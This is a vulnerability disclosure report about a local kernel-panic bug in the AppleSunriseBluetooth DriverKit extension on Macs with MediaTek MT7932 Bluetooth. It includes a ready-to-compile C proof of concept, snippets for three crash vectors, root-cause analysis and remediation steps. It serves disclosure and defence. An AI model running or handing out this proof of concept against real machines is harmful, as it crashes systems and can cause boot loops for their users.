# Unprivileged Kernel Panic via AppleSunriseBluetooth DriverKit Extension

## Summary

An unprivileged local process can trigger a kernel panic on Macs equipped with the MediaTek MT7932 Bluetooth chipset by repeatedly crashing the AppleSunriseBluetooth DriverKit extension (DEXT). The DEXT has `allow-any-userclient-access=true` in its entitlements, allowing any process — including sandboxed App Store apps — to open UserClients and call methods that crash the driver. After 3-5 crashes, the kernel's IOUserServer watchdog panics the system at `IOUserServer.cpp:4295`.

Three independent crash vectors were identified, all requiring zero entitlements.

## Affected Products

- macOS 26.3.2 (25D2140) — MacBook Neo (Mac17,5, A18 Pro / t8140)
- Any Mac shipping with MediaTek MT7932 Bluetooth (PCIe device IDs 0x7902/0x7922)

### NOT Affected

- MacBook Air M5 — uses Apple Centauri N1 Bluetooth (AppleCentauriBeta), which does NOT have `allow-any-userclient-access`, DOES have `app-sandbox`, and has no crash bugs
- iPhones — use Broadcom Bluetooth
- Older Macs — use Broadcom Bluetooth

The AppleSunriseBluetooth DEXT binary is present on ALL macOS installations but only loads on hardware with the MT7932 PCIe device.

## Reproduction

### Environment

- MacBook Neo (Mac17,5) or any Mac with MT7932 Bluetooth
- No entitlements, root, or sandbox escape needed

### Minimal Proof of Concept

Save as `bt_panic.c`:

```c
#include <IOKit/IOKitLib.h>
#include <stdio.h>
#include <unistd.h>

// WARNING: This WILL kernel panic the machine after 3-5 iterations.
int main() {
    for (int i = 0; i < 10; i++) {
        io_service_t svc = IOServiceGetMatchingService(
            kIOMainPortDefault,
            IOServiceMatching("AppleBluetoothModule"));
        if (!svc) { printf("BT service not found\n"); return 1; }

        io_connect_t conn;
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
        IOObjectRelease(svc);
        if (kr != KERN_SUCCESS) { printf("Open failed: 0x%x\n", kr); return 1; }

        // Trigger SendImage assertion crash (DEXT will SIGABRT)
        char data[16] = {0};
        IOConnectCallMethod(conn, 7, NULL, 0, data, sizeof(data), NULL, NULL, NULL, NULL);

        IOServiceClose(conn);
        printf("[%d] DEXT crashed, waiting for respawn...\n", i);
        sleep(2);
    }
    return 0;
}
```

Compile and run:
```bash
clang -framework IOKit -o bt_panic bt_panic.c
./bt_panic
```

The machine will kernel panic after 3-5 iterations.

## Three Independent Crash Vectors

### Vector 1: HCI IPC Write NULL Dereference

```c
// Open HCI IPC service, send empty write
IOServiceOpen(hci_ipc_service, mach_task_self(), 0, &conn);
IOConnectCallMethod(conn, 1, NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
```

- `OSData::getLength()` called on NULL at `hci_ipc_send_frame+76`
- SIGSEGV at address 0x0000000000000028

### Vector 2: SendImage Assertion Failure

```c
IOServiceOpen(bt_service, mach_task_self(), 0, &conn);
char data[16] = {0};
IOConnectCallMethod(conn, 7, NULL, 0, data, sizeof(data), NULL, NULL, NULL, NULL);
```

- `__assert_rtn` at `SendImage+1064` → `abort()`
- Fails for ALL input formats (empty, small, MTK header, 1KB, 64KB)

### Vector 3: ACL/SCO/ISO IPC Write

- Same NULL dereference path as Vector 1, but on ACL/SCO/ISO transport channels
- All four IPC channel types (HCI/ACL/SCO/ISO) are accessible without entitlements

## Root Cause Analysis

### Crash Chain

```
Unprivileged process
    ↓ IOServiceOpen (allow-any-userclient-access=true)
AppleSunriseBluetooth DEXT UserClient
    ↓ IOConnectCallMethod (write empty / SendImage / IPC write)
DEXT crash (SIGSEGV or SIGABRT)
    ↓ IOUserServer detects crash, increments counter
DEXT auto-restart
    ↓ Repeat 3-5 times
IOUserServer crash threshold exceeded (IOUserServer.cpp:4295)
    ↓ Kernel calls panic()
KERNEL PANIC
```

### Why the DEXT is Accessible

The `allow-any-userclient-access` entitlement on the DEXT tells IOKit to skip client entitlement checking. Combined with the use of `IOUserService` (rather than a kernel-gated class), any process can open a UserClient.

For comparison, the WiFi DEXT on the same MT7932 chip also has `allow-any-userclient-access=true` but uses `IOUserNetworkWLAN` as its IOKit matching class, which enforces client entitlements at the kernel level. The WiFi DEXT is properly protected; the Bluetooth DEXT is not.

### Static Analysis Confirmation

Ghidra analysis of the DEXT binary confirmed:

- **hci_ipc_send_frame:** No NULL check on `structureInput` parameter before calling `OSData::getLength()`
- **SendImage:** Maps arbitrary user data via `IOMemoryDescriptor::CreateMapping` with `structureInputSize=0xFFFFFFFF` (no size validation), then calls `_fw_img_download()` which triggers an assertion failure
- **Additional concerns:** TLSF custom allocator for firmware DMA buffers, `jtag_detect_enable` function in production binary, `test-driver` entitlement in production build

## Confirmed Panics

Three kernel panics occurred on the MacBook Neo, all at `IOUserServer.cpp:4295`:

1. **2026-03-12 19:36:31** — During initial BT UserClient probing (Phase 6.1)
2. **2026-03-13 12:30:08** — During BT IPC Channel Deep Probe (Phase 7.1)
3. **2026-03-13 ~14:00** — During mach_msg2 probing (generic IOKit scan inadvertently touched BT)

All three panics show identical backtrace through IOUserServer crash threshold detection.

## Impact

- **Availability:** Full system crash, forced reboot
- **Privileges required:** None
- **User interaction:** None
- **Boot loop potential:** A login item that triggers the BT crash loop would prevent normal boot
- **CVSS 3.1:** AV:L/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H — Score: 7.5 (High)

## Suggested Remediation

1. Remove `allow-any-userclient-access` from the AppleSunriseBluetooth DEXT entitlements
2. Use a kernel-gated IOKit matching class (like `IOUserNetworkWLAN` used by the WiFi DEXT) instead of the permissive `IOUserService`
3. Remove `test-driver` entitlement from production builds
4. Add NULL check in `hci_ipc_send_frame` before calling `OSData::getLength()`
5. Add input validation in `SendImage` before the assertion
6. IOUserServer should degrade gracefully (disable the driver) instead of panicking the system when a DEXT crash threshold is reached

## Third-Party Disclosure Requirement

> **⚠️ SRD Compliance Note:** This report was submitted to Apple Security Research on 2026-03-14. However, the Apple SRD program requires that bugs found in third-party code also be reported to the relevant third party.

The static analysis of the `AppleSunriseBluetooth` DriverKit extension revealed issues that originate in or are attributable to the MediaTek MT7932 firmware:

| Issue | Description | Recipient |
|-------|-------------|-----------|
| `jtag_detect_enable` in production binary | A JTAG debug enable function present in the production MT7932 firmware image suggests a debug/backdoor path left active in shipping hardware | **MediaTek PSIRT** |
| `test-driver` entitlement in production DEXT | A development-only entitlement (`com.apple.security.test-driver`) shipped in the production AppleSunriseBluetooth DEXT build | **MediaTek / Apple** |
| No firmware image validation in `SendImage` (V-004) | `structureInputSize=0xFFFFFFFF`, no signature check, no magic byte, only trivial `section_num < 0xB` check in the MediaTek Connac3 firmware download path | **MediaTek PSIRT** |

**Required action:** File a disclosure with MediaTek PSIRT (psirt@mediatek.com) covering the above three items, referencing Apple Report #2 (this report, submitted 2026-03-14) as the parent disclosure context. See `docs/srd-compliance.md` for tracking.

## Attachments

- `bt_panic.c` — Minimal PoC (10 lines)
- `panic-full-2026-03-12-193631.0002.panic` — Kernel panic log #1
- `panic-full-2026-03-13-123008.0002.panic` — Kernel panic log #2
- `com.apple.AppleSunriseBluetooth-2026-03-12-*.ips` — DEXT crash reports (3 files)
